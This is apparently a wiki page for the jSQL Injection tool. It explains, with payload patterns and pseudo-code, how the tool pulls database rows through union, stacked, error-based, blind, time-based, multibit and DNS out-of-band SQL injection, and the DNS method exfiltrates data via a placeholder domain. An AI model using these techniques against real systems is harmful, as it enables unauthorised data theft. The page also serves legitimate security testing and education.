`💉jSQL` is checking from the slowest to the fastest strategy in order to identify the best usable one and getting rows efficiently.

The slowest strategy gets a single character bit-by-bit with 7 requests, the fastest strategy gets large chunks of text with a single query.

The simplest strategy shows the rows directly in the source page, the worst usable strategy is not even based on anything displayed in the page.

> [!NOTE]
> Create an [issue](https://github.com/ron190/jsql-injection/issues) to share additional strategies you know.

> [!TIP]
> Switch to any confirmed strategy from the address bar menu, and compare how the process differs in the logs.

The following pseudo-code describes the extraction methods from the simplest to the most convoluted.

<hr>

## 1. Union — `union [select]`
Union-based is the standard strategy that extracts the most chars with the least amount of queries.

Response from the target contains directly the SQL result, so the process is really fast.
```sh
select row then show row

↘️ ~100k chars in 1 request
```

<hr>

## 2. Stack — `; [select]`
This strategy is basically identical to `Union` and also as efficient, though `Stack` query is working on few number of engines thus less frequently encountered. It can also trigger strategy `Time`.
```sh
select row then show row

↘️ ~100k chars in 1 request
```

<hr>

## 3. Error — `cast([select] as numeric)`
Database engine may run a buggy syntax processor which can be triggered by a specific forged SQL query. The result appears directly in the error message returned by the database, however with a size usually reduced significantly.

Error strategy gets the SQL result directly in the response so it's still really efficient, particularly useful when `Union` strategy is not working, even for query whose purpose is not to return any result like `INSERT`, `UPDATE` and `DELETE`.
```sh
select row then show row in internal error message

↘️ ~100 chars in 1 request
```

<hr>

## 4. Blind — `and [select]=true`
You may not get the result directly in the response for various reasons, nevertheless the target may still answer back to your query and display a specific given text for a specific query.

It means you can query the database and confirm or infirm any statement by interpreting the answer as a `Yes` or `No`, depending on the text existing in the response or not.

### 4.a Blind bit — in parallel
Given that each letter can be translated into its ASCII integer code, which in turn can be split into its binary components :
```
char:'a' ➡️ ascii:97 ➡️ bin:1100001
```

Then it means you can query the entire result bit-by-bit and char-by-char, even when the target does not return anything directly. It's significantly slower than `Union` or `Error`, though also faster than `Blind bin` as every bits can be fetched in parallel.
```sh
if Nth bit of ascii char X in the row is 1
then 🟢 show page A
else 🔴 show page B

↘️ Nth bit of ascii(X in the row) from 1 to 7 is 🟢 or 🔴 ?
➡️ pages:🟢;🟢;🔴;🔴;🔴;🔴;🟢 ➡️ bin:1100001 ➡️ ascii:97 ➡️ char:'a' in 7 requests
```

### 4.b Blind bin — in sequence
As any letter can be translated into its ASCII integer code from a range between 32 and 127, you can apply algorithm binary search instead of `Blind bit` to fetch results, for example when database does not provide bitwise feature.

So you test that the char is up or below the mid range boundary, then continue until the mid boundary is reduced to its minimum, to finally identify the char :
```
char:'a' ➡️ ascii:97 ➡️ bin search 97 in range 32 and 127 ?
32> 🟢mid>=79? >127 ➡️ 79> 🔴mid>=103? >127 ➡️ ... ➡️ 97> 🟢mid=97 >97
```

So you query char-by-char but you wait for each boundary checks in sequence, as it prevents parallel execution.
```sh
if char X in range between low and high boundaries
then 🟢 show page A
else 🔴 show page B

↘️ ascii(X in the row) between low and high boundaries is 🟢 or 🔴 ?
➡️ pages:🟢➡️🔴➡️🟢➡️... ➡️ ascii:97 ➡️ char:'a' in 7 requests
```

<hr>

## 5. Time — `and if([select]=true, sleep())`
When the target does not even return anything in the page, no SQL result, no specific text related to the query, you can still create statement confirmation for `Yes` or `No` based on the delay required to answer.

Like `Blind` the entire result is built either bit-by-bit or by mid boundaries, it's also even slower than `Blind` and strongly depends on the network quality and on the target reliability, consequently corrupted chars are possible when loading time is not reliable.

### 5.a Time bit — in parallel
```sh
if Nth bit of ascii char X in the row is 1
then 🟢 sleep 5s
else 🔴 no sleep
```

### 5.b Time bin — in sequence
```sh
if char X in range between low and high boundaries
then 🟢 sleep 5s
else 🔴 no sleep
```

<hr>

## 6. Multibit — `url?id=[select]`
Bitwise char parts are processed more efficiently than `Blind` when getting multiple bits using one query, yet the target requires to produce a set of 7 distinct responses to match any of the possible groups of triple `Yes` and `No` combination.

Typical use case is a market site loading product page by id which returns a distinct content for each id (eg. `?id=1`, `?id=2`, etc).
```sh
     if Nth bit-group of char X in row is 000 then 🔴🔴🔴 show page A
else if Nth bit-group of char X in row is 001 then 🔴🔴🟢 show page B
...
else if Nth bit-group of char X in row is 110 then 🟢🟢🔴 show page F
else if Nth bit-group of char X in row is 111 then 🟢🟢🟢 show page G

↘️ Nth bits-group of ascii(X in row) from 1 to 3 ?
➡️ pages:🔴🔴🟢;🟢🔴🔴;🔴🔴🟢 ➡️ bin:1100001 ➡️ ascii:97 ➡️ char:'a' in 3 requests
```

<hr>

## 7. DNS — `and call([select].bob.com)`

This literal out-of-band strategy calls your web domain with the SQL result forming the subdomain, so your domain then forwards the DNS query to your machine that is running a local DNS server embedded into jSQL in order to fetch the result.

Multiple factors are limiting the content like the domain length and chars, but aggregating all the chunks is still faster than querying all the bits.

To easily test the strategy locally on a compatible database like MySQL and UNC system like windows, just set your system DNS address to your own computer address instead of setting your usual box address.
```mermaid
graph LR
subgraph "Registrar<br>or Local DNS"
    registrar([bob.com<br>⬇️<br>1.2.3.4])
end
subgraph "Apache<br>PHP"
    mysql[(MySQL)]
end  
subgraph jSQL Injection on 1.2.3.4
    gui(GUI)
    direction TB
    model("💉Model")
    dns("Dns on :53")
end

gui -.-> model
mysql -. "call<br>mysql-v8.bob.com<br>2️⃣" .-> registrar
registrar -. forward<br>3️⃣ .-> dns
model -. "select version().bob.com<br>1️⃣" .-> mysql
dns -.-> model
```
```sh
select row and call dns domain then wait and read dns server logs

↘️ ~14 chars in 1 request
```

<hr>

## Summary

||Speed|Read<br>bits|Page<br>Diff|Show<br>rows|Show on<br>`INSERT`|Show on<br>`UPDATE`|Show on<br>`DELETE`|Show on<br>`ORDER BY`
|-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|
|`Time bin`|:snail::snail::snail:|||❌|❌|❌|❌|❌
|`Time bit`|:snail::snail::snail:|✔||❌|❌|❌|❌|❌
|`Blind bin`|:snail::snail:||✔|❌|❌|❌|❌|❌
|`Blind bit`|:snail::snail:|✔|✔|❌|❌|❌|❌|❌
|`Multibit`|:snail:|✔|✔|❌|❌|❌|❌|❌
|`Dns`|:zap:|||✔|✔|✔|✔|✔
|`Error`|:zap::zap:|||✔|✔|✔|✔|✔
|`Stack`|:zap::zap::zap:|||(✔)|❌|❌|❌|❌
|`Union`|:zap::zap::zap:|||✔|❌|❌|❌|❌

## Other strategies (not implemented yet)
* Position: get `Boolean` result from a limited chars map, reducing from 7 to 3 queries
* Duality: combine `Time` with `Blind` to extract 2 bits directly
* Ascii: convert each char to ASCII code and open matching page id similarly to `Multibit`

___
<div align=right>Previous topic: [[General]], Next topic: [[Insight]]</div>